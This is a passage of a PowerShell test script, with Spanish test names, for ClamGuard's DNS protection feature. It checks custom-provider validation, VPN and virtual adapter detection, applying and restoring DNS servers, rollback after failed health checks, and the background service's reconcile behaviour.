    Check 'DNS: Personalizado con dos IPv4 validas, sin IPv6 ni DoH' ($pi -ne $null -and (($pi.V4 -join ',') -eq '192.168.1.53,192.168.1.54') -and $pi.V6.Length -eq 0 -and $pi.DohTemplate -eq $null)
    $pi = [ClamGuard.DnsProviders]::Get($cu, '192.168.1.53', 'fd00::53')
    Check 'DNS: Personalizado con IPv6 opcional' ($pi -ne $null -and (($pi.V6 -join ',') -eq 'fd00::53'))
    Check 'DNS: Personalizado con 999.1.1.1 no es valido' ($null -eq [ClamGuard.DnsProviders]::Get($cu, '999.1.1.1', ''))
    Check 'DNS: Personalizado con texto, vacio, "1" o tres IP no es valido' (($null -eq [ClamGuard.DnsProviders]::Get($cu, 'abc', '')) -and ($null -eq [ClamGuard.DnsProviders]::Get($cu, '', '')) -and ($null -eq [ClamGuard.DnsProviders]::Get($cu, '1', '')) -and ($null -eq [ClamGuard.DnsProviders]::Get($cu, '1.1.1.1,2.2.2.2,3.3.3.3', '')))
    Check 'DNS: Personalizado con IPv6 no valida o una IPv4 en el campo IPv6 no es valido' (($null -eq [ClamGuard.DnsProviders]::Get($cu, '192.168.1.53', 'abc')) -and ($null -eq [ClamGuard.DnsProviders]::Get($cu, '192.168.1.53', '10.0.0.1')) -and ($null -eq [ClamGuard.DnsProviders]::Get($cu, 'fd00::1', '')))

    # Adaptadores virtuales y de VPN.
    function Test-Virt([string]$name, [string]$desc) {
        $a = New-Object ClamGuard.AdapterDns
        $a.Name = $name; $a.Description = $desc
        return [ClamGuard.DnsPlanner]::IsVirtualOrVpn($a)
    }
    Check 'DNS: WireGuard Tunnel es VPN' (Test-Virt 'wg0' 'WireGuard Tunnel')
    Check 'DNS: TAP-Windows Adapter V9 es VPN' (Test-Virt 'Ethernet 3' 'TAP-Windows Adapter V9')
    Check 'DNS: Hyper-V, WSL, VirtualBox, VMware, WAN Miniport, OpenVPN, Tailscale, ZeroTier, AnyConnect y Fortinet son virtuales o VPN' ((Test-Virt 'vEthernet (WSL)' 'Hyper-V Virtual Ethernet Adapter') -and (Test-Virt 'Ethernet 2' 'VirtualBox Host-Only Ethernet Adapter') -and (Test-Virt 'VMnet8' 'VMware Virtual Ethernet Adapter for VMnet8') -and (Test-Virt 'x' 'WAN Miniport (IP)') -and (Test-Virt 'x' 'OpenVPN Data Channel Offload') -and (Test-Virt 'Tailscale' 'Tailscale Tunnel') -and (Test-Virt 'x' 'ZeroTier Virtual Port') -and (Test-Virt 'x' 'Cisco AnyConnect Secure Mobility Client Virtual Miniport Adapter for Windows x64') -and (Test-Virt 'x' 'Fortinet SSL VPN Virtual Ethernet Adapter') -and (Test-Virt 'x' 'TUN adapter'))
    Check 'DNS: Intel(R) Wi-Fi 6 AX201 no es virtual' (-not (Test-Virt 'Wi-Fi' 'Intel(R) Wi-Fi 6 AX201 160MHz'))
    Check 'DNS: un adaptador fisico corriente no es virtual' (-not (Test-Virt 'Ethernet' 'Realtek PCIe GbE Family Controller'))

    # Activar con Cloudflare.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    $r = [ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    Check 'DNS: Enable devuelve Applied' ($r -eq [ClamGuard.DnsResult]::Applied) ([string]$r)
    Check 'DNS: wifi y ethernet con 1.1.1.2 y 1.0.0.2' ($net.S4('wifi') -eq '1.1.1.2,1.0.0.2' -and $net.S4('eth') -eq '1.1.1.2,1.0.0.2') ($net.Joined())
    Check 'DNS: IPv6 del proveedor solo en el adaptador con IPv6' ($net.S6('wifi') -eq '2606:4700:4700::1112,2606:4700:4700::1002' -and $net.S6('eth') -eq '') ($net.Joined())
    Check 'DNS: el adaptador Hyper-V no se toca' ($net.CallsFor('hv') -eq 0 -and $net.S4('hv') -eq '172.20.0.1' -and $bk.Find('hv') -eq $null) ($net.Joined())
    $ew = $bk.Find('wifi'); $ee = $bk.Find('eth')
    Check 'DNS: la copia tiene wifi=DHCP y ethernet=192.168.1.1' ($ew -ne $null -and $ew.Previous.Dhcp4 -and $ee -ne $null -and -not $ee.Previous.Dhcp4 -and (($ee.Previous.Servers4 -join ',') -eq '192.168.1.1') -and -not $ew.Modified -and -not $ee.Modified)
    Check 'DNS: comprobacion de salud con www.microsoft.com' ($net.Resolved -contains 'www.microsoft.com')
    Check 'DNS: la copia se guarda en dns-backup.json' (Test-Path $dnsFile)
    Check 'DNS: sin DoH no se llama a SetDoh' (-not ($net.Joined() -like '*doh:*'))
    $ld = [ClamGuard.DnsBackupStore]::Load()
    Check 'DNS: la copia guardada se vuelve a leer igual' ($ld.Entries.Count -eq 2 -and $ld.Find('wifi').Previous.Dhcp4 -and (($ld.Find('eth').Previous.Servers4 -join ',') -eq '192.168.1.1'))

    # Desactivar.
    $net.Calls.Clear()
    $fl = $net.Flushes
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    $w = $net.Get('wifi'); $e = $net.Get('eth')
    Check 'DNS: Disable deja wifi=DHCP y ethernet=192.168.1.1' ($w.Dhcp4 -and $w.Servers4.Length -eq 0 -and -not $e.Dhcp4 -and $net.S4('eth') -eq '192.168.1.1') ($net.Joined())
    Check 'DNS: Disable vacia la cache' ($net.Flushes -gt $fl)
    Check 'DNS: Disable deja la copia vacia y sin archivo' ($bk.Entries.Count -eq 0 -and -not (Test-Path $dnsFile))
    Check 'DNS: Disable no toca el adaptador Hyper-V' ($net.CallsFor('hv') -eq 0)

    # Review Focus 3: el DNS no responde en esta red.
    $net = New-DnsNet
    $net.Healthy = $false
    $bk = New-Object ClamGuard.DnsBackup
    $r = [ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $w = $net.Get('wifi'); $e = $net.Get('eth')
    Check 'DNS: sin respuesta devuelve HealthFailed' ($r -eq [ClamGuard.DnsResult]::HealthFailed) ([string]$r)
    Check 'DNS: sin respuesta, wifi y ethernet restaurados' ($w.Dhcp4 -and $w.Dhcp6 -and $w.Servers4.Length -eq 0 -and $w.Servers6.Length -eq 0 -and -not $e.Dhcp4 -and $net.S4('eth') -eq '192.168.1.1' -and $net.S4('hv') -eq '172.20.0.1') ($net.Joined())
    Check 'DNS: sin respuesta, la copia queda vacia' ($bk.Entries.Count -eq 0 -and -not (Test-Path $dnsFile))

    # Fallo a mitad: el segundo adaptador lanza una excepcion.
    $net = New-DnsNet
    $net.ThrowOn = 'eth'
    $bk = New-Object ClamGuard.DnsBackup
    $r = [ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $w = $net.Get('wifi')
    Check 'DNS: un error al aplicar devuelve Failed' ($r -eq [ClamGuard.DnsResult]::Failed) ([string]$r)
    Check 'DNS: un error al aplicar deshace los adaptadores ya cambiados' ($w.Dhcp4 -and $w.Servers4.Length -eq 0 -and $net.S4('eth') -eq '192.168.1.1') ($net.Joined())

    # Cambio de proveedor con la opcion activa.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $r = [ClamGuard.DnsPlanner]::Enable($net, $ag, '', '', $bk)
    Check 'DNS: cambio a AdGuard con la opcion activa' ($r -eq [ClamGuard.DnsResult]::Applied -and $net.S4('wifi') -eq '94.140.14.14,94.140.15.15' -and $net.S4('eth') -eq '94.140.14.14,94.140.15.15' -and $net.S6('wifi') -eq '2a10:50c0::ad1:ff,2a10:50c0::ad2:ff') ($net.Joined())
    Check 'DNS: al cambiar de proveedor la copia sigue siendo la original' ($bk.Entries.Count -eq 2 -and $bk.Find('wifi').Previous.Dhcp4 -and (($bk.Find('eth').Previous.Servers4 -join ',') -eq '192.168.1.1'))
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: tras cambiar de proveedor, Disable vuelve a lo de antes de ClamGuard' ($net.Get('wifi').Dhcp4 -and $net.S4('eth') -eq '192.168.1.1') ($net.Joined())

    # Revision final I-3: DoH desactivado en 1.5.0 (sin probar en Windows 11).
    Check 'DNS: DoH desactivado en esta version (un solo interruptor)' (-not [ClamGuard.DnsFeatures]::DohEnabled)
    Check 'DNS: el adaptador real no ofrece DoH' (-not (New-Object ClamGuard.RealNetworkConfig).SupportsDoh)
    $net = New-DnsNet
    $net.Doh = $true
    $bk = New-Object ClamGuard.DnsBackup
    $r = [ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    Check 'DNS: con DoH desactivado no se llama a SetDoh aunque el adaptador lo admita' ($r -eq [ClamGuard.DnsResult]::Applied -and -not ($net.Joined() -like '*doh:*') -and -not $bk.Find('wifi').DohApplied) ($net.Joined())
    [ClamGuard.DnsPlanner]::Disable($net, $bk)

    # DoH (Windows 11): solo cuando se active el interruptor.
    if ([ClamGuard.DnsFeatures]::DohEnabled) {
    $net = New-DnsNet
    $net.Doh = $true
    $net.Get('wifi').DohMode = 'off'
    [void]$net.Templates.Add('1.1.1.2'); [void]$net.Templates.Add('1.0.0.2')
    [void]$net.Templates.Add('2606:4700:4700::1112'); [void]$net.Templates.Add('2606:4700:4700::1002')
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $pref = [ClamGuard.DnsPlanner]::DohPreferred
    Check 'DNS: SetDoh con la plantilla de Cloudflare y cifrado preferido en wifi y ethernet' (($net.Calls -contains ('doh:wifi:' + $cfT + '|' + $pref)) -and ($net.Calls -contains ('doh:eth:' + $cfT + '|' + $pref))) ($net.Joined())
    Check 'DNS: SetDoh nunca en el adaptador Hyper-V' ($net.CallsFor('hv') -eq 0)
    Check 'DNS: las plantillas que trae Windows no se apuntan como anadidas' ($bk.AddedDohServers.Count -eq 0) (($bk.AddedDohServers) -join ',')
    Check 'DNS: la copia guarda el modo DoH anterior' ($bk.Find('wifi').Previous.DohMode -eq 'off' -and $bk.Find('wifi').DohApplied)
    [void][ClamGuard.DnsPlanner]::Enable($net, $ag, '', '', $bk)
    Check 'DNS: SetDoh con la plantilla de AdGuard al cambiar' ($net.Calls -contains ('doh:wifi:' + $agT + '|' + $pref)) ($net.Joined())
    Check 'DNS: se apuntan las plantillas que anade ClamGuard' (($bk.AddedDohServers -contains '94.140.14.14') -and ($bk.AddedDohServers -contains '94.140.15.15') -and ($bk.AddedDohServers -contains '2a10:50c0::ad1:ff') -and -not ($bk.AddedDohServers -contains '1.1.1.2')) (($bk.AddedDohServers) -join ',')
    $net.Calls.Clear()
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: Disable quita solo las plantillas que anadio ClamGuard' (($net.Removed -contains '94.140.14.14') -and ($net.Removed -contains '2a10:50c0::ad2:ff') -and -not ($net.Removed -contains '1.1.1.2') -and -not ($net.Removed -contains '1.0.0.2')) (($net.Removed) -join ',')
    Check 'DNS: Disable restaura el modo DoH anterior por adaptador' ($net.Get('wifi').DohMode -eq 'off' -and $net.Get('eth').DohMode -eq $null) ($net.Joined())
    $net = New-DnsNet
    $net.Doh = $true
    $bk = New-Object ClamGuard.DnsBackup
    $r = [ClamGuard.DnsPlanner]::Enable($net, $cu, '192.168.1.53', '', $bk)
    Check 'DNS: Personalizado se aplica sin DoH' ($r -eq [ClamGuard.DnsResult]::Applied -and $net.S4('eth') -eq '192.168.1.53' -and -not ($net.Joined() -like '*doh:*')) ($net.Joined())
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    }

    # Reconcile: cambiado por otro programa (VPN).
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $net.Get('eth').Servers4 = [string[]]@('10.8.0.1')
    $net.Calls.Clear()
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: Reconcile marca Modified la ethernet cambiada a 10.8.0.1' ($bk.Find('eth').Modified -and -not $bk.Find('wifi').Modified)
    Check 'DNS: Reconcile no pisa el adaptador modificado' ($net.CallsFor('eth') -eq 0 -and $net.S4('eth') -eq '10.8.0.1') ($net.Joined())
    Check 'DNS: la marca Modified se guarda' ([ClamGuard.DnsBackupStore]::Load().Find('eth').Modified)
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: un segundo Reconcile sigue sin tocarlo' ($net.CallsFor('eth') -eq 0)
    [void][ClamGuard.DnsPlanner]::Enable($net, $ag, '', '', $bk)
    Check 'DNS: cambiar de proveedor no pisa el adaptador modificado' ($net.S4('eth') -eq '10.8.0.1' -and $net.S4('wifi') -eq '94.140.14.14,94.140.15.15') ($net.Joined())
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: Disable deja la ethernet modificada en 10.8.0.1 y descarta su copia' ($net.S4('eth') -eq '10.8.0.1' -and $bk.Entries.Count -eq 0 -and $net.Get('wifi').Dhcp4) ($net.Joined())

    # Reconcile: adaptador nuevo.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    [void]$net.Add('usb', 'Ethernet 4', 'ASIX AX88179 USB 3.0 to Gigabit Ethernet Adapter', $false, [string[]]@('192.168.8.1'), $false)
    [void]$net.Add('wg', 'wg0', 'WireGuard Tunnel', $false, [string[]]@('10.2.0.1'), $false)
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: Reconcile guarda y protege un adaptador nuevo' ($bk.Find('usb') -ne $null -and (($bk.Find('usb').Previous.Servers4 -join ',') -eq '192.168.8.1') -and $net.S4('usb') -eq '1.1.1.2,1.0.0.2') ($net.Joined())
    Check 'DNS: Reconcile no toca un adaptador de VPN nuevo' ($bk.Find('wg') -eq $null -and $net.CallsFor('wg') -eq 0)
    Check 'DNS: Reconcile no cambia los ya protegidos' (-not $bk.Find('wifi').Modified -and -not $bk.Find('eth').Modified)
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: Disable restaura tambien el adaptador nuevo' ($net.S4('usb') -eq '192.168.8.1')
    # Adaptador nuevo en una red que no responde: se deja como estaba y no se reintenta.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    # Solo el adaptador nuevo esta activo (los ya protegidos se comprueban aparte, ver I-1).
    $offW = $net.Get('wifi'); $offE = $net.Get('eth')
    [void]$net.List.Remove($offW); [void]$net.List.Remove($offE)
    [void]$net.Add('usb', 'Ethernet 4', 'ASIX AX88179 USB 3.0 to Gigabit Ethernet Adapter', $false, [string[]]@('192.168.8.1'), $false)
    $net.Healthy = $false
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: adaptador nuevo sin respuesta se restaura' ($net.S4('usb') -eq '192.168.8.1' -and $bk.Find('usb') -ne $null -and $bk.Find('usb').Modified) ($net.Joined())
    $net.Calls.Clear()
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: y no se reintenta cada 5 min' ($net.CallsFor('usb') -eq 0) ($net.Joined())
    $net.List.Add($offW); $net.List.Add($offE)
    [ClamGuard.DnsPlanner]::Disable($net, $bk)

    # Fix 1 (I1): direcciones de Personalizado en forma canonica y comparadas como IP.
    $pi = [ClamGuard.DnsProviders]::Get($cu, '192.168.1.53', 'FD00:0:0:0::0053')
    Check 'DNS: Personalizado guarda la IPv6 en forma canonica' ($pi -ne $null -and (($pi.V6 -join ',') -eq 'fd00::53')) (($pi.V6) -join ',')
    Check 'DNS: Personalizado con ceros a la izquierda en IPv4 no es valido' ($null -eq [ClamGuard.DnsProviders]::Get($cu, '192.168.001.053', ''))
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cu, '192.168.1.53', 'FD00:0:0:0::0053', $bk)
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cu, '192.168.1.53', 'FD00:0:0:0::0053', $bk)
    Check 'DNS: Reconcile no marca Modified una IPv6 de Personalizado escrita sin abreviar' (-not $bk.Find('wifi').Modified -and -not $bk.Find('eth').Modified) ($net.S6('wifi'))
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $net.Get('wifi').Servers6 = [string[]]@('2606:4700:4700:0::1112', '2606:4700:4700::1002')
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: Reconcile compara las direcciones como IP, no como texto' (-not $bk.Find('wifi').Modified)
    [ClamGuard.DnsPlanner]::Disable($net, $bk)

    # Fix 1 (I2): adaptador nuevo sin respuesta cuya restauracion falla.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $offW = $net.Get('wifi'); $offE = $net.Get('eth')
    [void]$net.List.Remove($offW); [void]$net.List.Remove($offE)
    [void]$net.Add('usb', 'Ethernet 4', 'ASIX AX88179 USB 3.0 to Gigabit Ethernet Adapter', $false, [string[]]@('192.168.8.1'), $false)
    $net.Healthy = $false
    $net.ThrowOnServers = '192.168.8.1'
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: si no se pudo restaurar el adaptador nuevo, no se marca Modified y se conserva su copia' ($bk.Find('usb') -ne $null -and -not $bk.Find('usb').Modified -and (($bk.Find('usb').Previous.Servers4 -join ',') -eq '192.168.8.1')) ($net.Joined())
    Check 'DNS: esa copia sigue en dns-backup.json' ([ClamGuard.DnsBackupStore]::Load().Find('usb') -ne $null)
    $net.ThrowOnServers = $null
    $net.Healthy = $true
    $net.List.Add($offW); $net.List.Add($offE)
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: Disable restaura despues el adaptador nuevo' ($net.S4('usb') -eq '192.168.8.1' -and $bk.Entries.Count -eq 0) ($net.Joined())

    # Revision final I-1: un adaptador ya protegido en una red que bloquea el proveedor.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $net.Resolved.Clear(); $net.Calls.Clear()
    $r = [ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: Reconcile comprueba la salud de los adaptadores ya protegidos' ($net.Resolved.Count -gt 0 -and $r -eq [ClamGuard.DnsResult]::Applied -and $net.Calls.Count -eq 0) ([string]$r + ' ' + $net.Joined())
    $net.Healthy = $false
    $r = [ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    $w = $net.Get('wifi')
    Check 'DNS: si el proveedor deja de responder en la red, Reconcile devuelve HealthFailed' ($r -eq [ClamGuard.DnsResult]::HealthFailed) ([string]$r)
    Check 'DNS: y restaura el DNS anterior de todos los adaptadores' ($w.Dhcp4 -and $w.Servers4.Length -eq 0 -and $net.S4('eth') -eq '192.168.1.1' -and $bk.Entries.Count -eq 0 -and -not (Test-Path $dnsFile)) ($net.Joined())
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $net.Get('wifi').Servers4 = [string[]]@('10.8.0.1'); $net.Get('eth').Servers4 = [string[]]@('10.8.0.1')
    $net.Healthy = $false
    $net.Resolved.Clear()
    $r = [ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: sin adaptadores protegidos no se comprueba ni se restaura nada' ($r -eq [ClamGuard.DnsResult]::Applied -and $net.Resolved.Count -eq 0 -and $net.S4('eth') -eq '10.8.0.1') ([string]$r + ' ' + $net.Joined())
    [ClamGuard.DnsPlanner]::Disable($net, $bk)

    # Revision final I-2: adaptador ausente (base o USB desenchufados) al desactivar.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $ethA = $net.Get('eth')
    [void]$net.List.Remove($ethA)
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: Disable conserva la copia de un adaptador ausente' ($bk.Entries.Count -eq 1 -and $bk.Find('eth') -ne $null -and (Test-Path $dnsFile) -and $net.Get('wifi').Dhcp4) ($net.Joined())
    Check 'DNS: el adaptador ausente aparece en lo que queda sin restaurar' ([ClamGuard.DnsProtection]::LeftoverText($bk) -eq 'Ethernet (192.168.1.1)') ([ClamGuard.DnsProtection]::LeftoverText($bk))
    Check 'DNS: tras desactivar la copia ya no dice que haya un proveedor aplicado' ($bk.AppliedKey -eq $null) ($bk.AppliedKey)
    $net.List.Add($ethA)
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: al volver el adaptador, Disable lo restaura' ($net.S4('eth') -eq '192.168.1.1' -and $bk.Entries.Count -eq 0 -and -not (Test-Path $dnsFile)) ($net.Joined())

    # Revision final T5-M1: si la copia no llega al disco no se toca ningun adaptador.
    New-Item -ItemType Directory -Path $dnsFile -Force | Out-Null
    try {
        $net = New-DnsNet
        $bk = New-Object ClamGuard.DnsBackup
        $r = [ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
        Check 'DNS: si no se puede guardar la copia, Enable devuelve Failed sin tocar nada' ($r -eq [ClamGuard.DnsResult]::Failed -and $net.CallsFor('wifi') -eq 0 -and $net.CallsFor('eth') -eq 0) ([string]$r + ' ' + $net.Joined())
    } finally {
        Remove-Item -Recurse -Force $dnsFile -ErrorAction SilentlyContinue
        Remove-Item -Force ($dnsFile + '.tmp') -ErrorAction SilentlyContinue
    }

    # Revision final T5-M5: aparece IPv6 en un adaptador protegido que no lo tenia.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    [void][ClamGuard.DnsPlanner]::Enable($net, $cf, '', '', $bk)
    $net.Get('eth').HasIPv6 = $true
    [void][ClamGuard.DnsPlanner]::Reconcile($net, $cf, '', '', $bk)
    Check 'DNS: aparecer IPv6 no marca Modified un adaptador protegido' (-not $bk.Find('eth').Modified) ($net.Joined())
    [void][ClamGuard.DnsPlanner]::Enable($net, $ag, '', '', $bk)
    Check 'DNS: al cambiar de proveedor no se pone IPv6 donde antes no habia' ($net.S4('eth') -eq '94.140.14.14,94.140.15.15' -and $net.S6('eth') -eq '') ($net.Joined())
    [ClamGuard.DnsPlanner]::Disable($net, $bk)
    Check 'DNS: y al desactivar vuelve a 192.168.1.1' ($net.S4('eth') -eq '192.168.1.1' -and $bk.Entries.Count -eq 0) ($net.Joined())

    # Personalizado no valido: no cambia nada.
    $net = New-DnsNet
    $bk = New-Object ClamGuard.DnsBackup
    $r = [ClamGuard.DnsPlanner]::Enable($net, $cu, '999.1.1.1', '', $bk)
    Check 'DNS: Personalizado con 999.1.1.1 no cambia nada' ($r -eq [ClamGuard.DnsResult]::InvalidProvider -and $net.Calls.Count -eq 0 -and $bk.Entries.Count -eq 0 -and -not (Test-Path $dnsFile)) ([string]$r + ' ' + $net.Joined())
} catch {
    Check 'DNS: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    $dnsLeft = Join-Path $env:CLAMGUARD_DATA 'dns-backup.json'
    if (Test-Path $dnsLeft) { Remove-Item -Force $dnsLeft -ErrorAction SilentlyContinue }
}

Section 'Proteccion: DNS aplicado por el servicio y restaurado al desinstalar'
$dnsSj = Join-Path $env:CLAMGUARD_DATA 'settings.json'
$dnsSjBackup = $null
if (Test-Path $dnsSj) { $dnsSjBackup = [IO.File]::ReadAllText($dnsSj) }
$dnsOldFactory = $null; $dnsOldSink = $null; $dnsOldHook = $null
try {
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public static class DnsSvcHooks
{
    public static List<string> Events = new List<string>();
    public static List<string> Order = new List<string>();
    public static int Created;
    public static Func<bool, ClamGuard.INetworkConfig> Fixed(ClamGuard.INetworkConfig n)
    {
        return delegate (bool includeInactive) { Created++; return n; };
    }
    public static Func<bool, ClamGuard.INetworkConfig> Throwing()
    {
        return delegate (bool includeInactive) { throw new InvalidOperationException("WMI no disponible"); };
    }
    public static Action<string> Sink() { return delegate (string m) { Events.Add(m); }; }
    // Como RealNetworkConfig: sin includeInactive no aparecen los adaptadores desconectados.
    public static Func<bool, ClamGuard.INetworkConfig> WithInactive(ClamGuard.INetworkConfig n, HashSet<string> inactive)
    {
        return delegate (bool includeInactive) { return includeInactive ? n : new DnsActiveOnlyNet(n, inactive); };
    }
    public static Action<ClamGuard.INetworkConfig> Recording(Action<ClamGuard.INetworkConfig> inner)
    {
        return delegate (ClamGuard.INetworkConfig n) { Order.Add("dns"); inner(n); };
    }
}
public class DnsActiveOnlyNet : ClamGuard.INetworkConfig, ClamGuard.IDohTemplates
{
    private readonly ClamGuard.INetworkConfig _n;
    private readonly HashSet<string> _inactive;
    public DnsActiveOnlyNet(ClamGuard.INetworkConfig n, HashSet<string> inactive) { _n = n; _inactive = inactive; }
    public IList<ClamGuard.AdapterDns> Adapters()
    {
        List<ClamGuard.AdapterDns> r = new List<ClamGuard.AdapterDns>();
        foreach (ClamGuard.AdapterDns a in _n.Adapters()) if (!_inactive.Contains(a.Id)) r.Add(a);
        return r;
    }
    public void SetDns(string id, string[] v4, string[] v6) { _n.SetDns(id, v4, v6); }
    public void SetDhcp(string id) { _n.SetDhcp(id); }
    public void SetDoh(string id, string template, string mode) { _n.SetDoh(id, template, mode); }
    public bool Resolves(string host) { return _n.Resolves(host); }
    public void FlushCache() { _n.FlushCache(); }
    public bool SupportsDoh { get { return _n.SupportsDoh; } }
    public bool HasDohTemplate(string server) { ClamGuard.IDohTemplates t = _n as ClamGuard.IDohTemplates; return t != null && t.HasDohTemplate(server); }
    public void RemoveDohTemplate(string server) { ClamGuard.IDohTemplates t = _n as ClamGuard.IDohTemplates; if (t != null) t.RemoveDohTemplate(server); }
}
"@
    $DP = [ClamGuard.DnsProtection]
    $dnsOldFactory = $DP::NetworkFactory
    $dnsOldSink = $DP::EventSink
    $dnsOldHook = $DP::UninstallHook
    $DP::EventSink = [DnsSvcHooks]::Sink()
    $dnsFile = Join-Path $env:CLAMGUARD_DATA 'dns-backup.json'
    $hfText = 'El DNS elegido no responde en esta red; se ha restaurado el anterior'

    function Set-DnsSettings([bool]$enabled, [string]$provider, [string]$v4, [string]$v6) {
        $s = [ClamGuard.AppSettings]::Load()
        $s.DnsProtectionEnabled = $enabled
        $s.DnsProvider = $provider
        $s.DnsCustomV4 = $v4
        $s.DnsCustomV6 = $v6
        $s.Save()
    }

    # Ajustes por defecto.
    $d = New-Object ClamGuard.AppSettings
    Check 'DNS servicio: desactivada por defecto, cloudflare, sin IP propias' ((-not $d.DnsProtectionEnabled) -and $d.DnsProvider -eq 'cloudflare' -and $d.DnsCustomV4 -eq '' -and $d.DnsCustomV6 -eq '')
    Set-DnsSettings $true 'AdGuard' '' ''
    $ld = [ClamGuard.AppSettings]::Load()
    Check 'DNS servicio: los ajustes Dns* se guardan y se leen (proveedor en minusculas)' ($ld.DnsProtectionEnabled -and $ld.DnsProvider -eq 'adguard')
    Set-DnsSettings $false 'nada' $null $null
    $ld = [ClamGuard.AppSettings]::Load()
    Check 'DNS servicio: proveedor desconocido vuelve a cloudflare e IP nulas a vacio' ($ld.DnsProvider -eq 'cloudflare' -and $ld.DnsCustomV4 -eq '' -and $ld.DnsCustomV6 -eq '')

    # El servicio aplica, vigila y desactiva.
    $net = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    $worker = New-Object ClamGuard.DnsServiceWorker
    $r = $worker.RunOnce()
    Check 'DNS servicio: con la opcion desactivada no se toca nada' ($r -eq $null -and $net.Calls.Count -eq 0 -and -not (Test-Path $dnsFile)) ($net.Joined())
    Set-DnsSettings $true 'cloudflare' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: al activar, aplica Cloudflare' ($r -eq [ClamGuard.DnsResult]::Applied -and $net.S4('wifi') -eq '1.1.1.2,1.0.0.2' -and $net.S4('eth') -eq '1.1.1.2,1.0.0.2' -and (Test-Path $dnsFile)) ([string]$r + ' ' + $net.Joined())
    $net.Calls.Clear()
    $r = $worker.RunOnce()
    Check 'DNS servicio: la comprobacion periodica no vuelve a aplicar' ($net.Calls.Count -eq 0) ($net.Joined())
    [void]$net.Add('usb', 'Ethernet 4', 'ASIX AX88179 USB 3.0 to Gigabit Ethernet Adapter', $false, [string[]]@('192.168.8.1'), $false)
    $r = $worker.RunOnce()
    Check 'DNS servicio: la comprobacion periodica protege un adaptador nuevo' ($net.S4('usb') -eq '1.1.1.2,1.0.0.2') ($net.Joined())
    Set-DnsSettings $true 'adguard' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: al cambiar de proveedor se aplica AdGuard' ($r -eq [ClamGuard.DnsResult]::Applied -and $net.S4('wifi') -eq '94.140.14.14,94.140.15.15' -and $net.S4('usb') -eq '94.140.14.14,94.140.15.15') ([string]$r + ' ' + $net.Joined())
    Check 'DNS servicio: tras cambiar de proveedor ningun adaptador queda Modified' (-not ([ClamGuard.DnsBackupStore]::Load().Find('wifi').Modified) -and -not ([ClamGuard.DnsBackupStore]::Load().Find('eth').Modified))
    Set-DnsSettings $false 'adguard' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: al desactivar se restaura todo y se borra la copia' ($net.Get('wifi').Dhcp4 -and $net.S4('eth') -eq '192.168.1.1' -and $net.S4('usb') -eq '192.168.8.1' -and -not (Test-Path $dnsFile)) ($net.Joined())

    # HealthFailed al cambiar los ajustes.
    $net = New-DnsNet
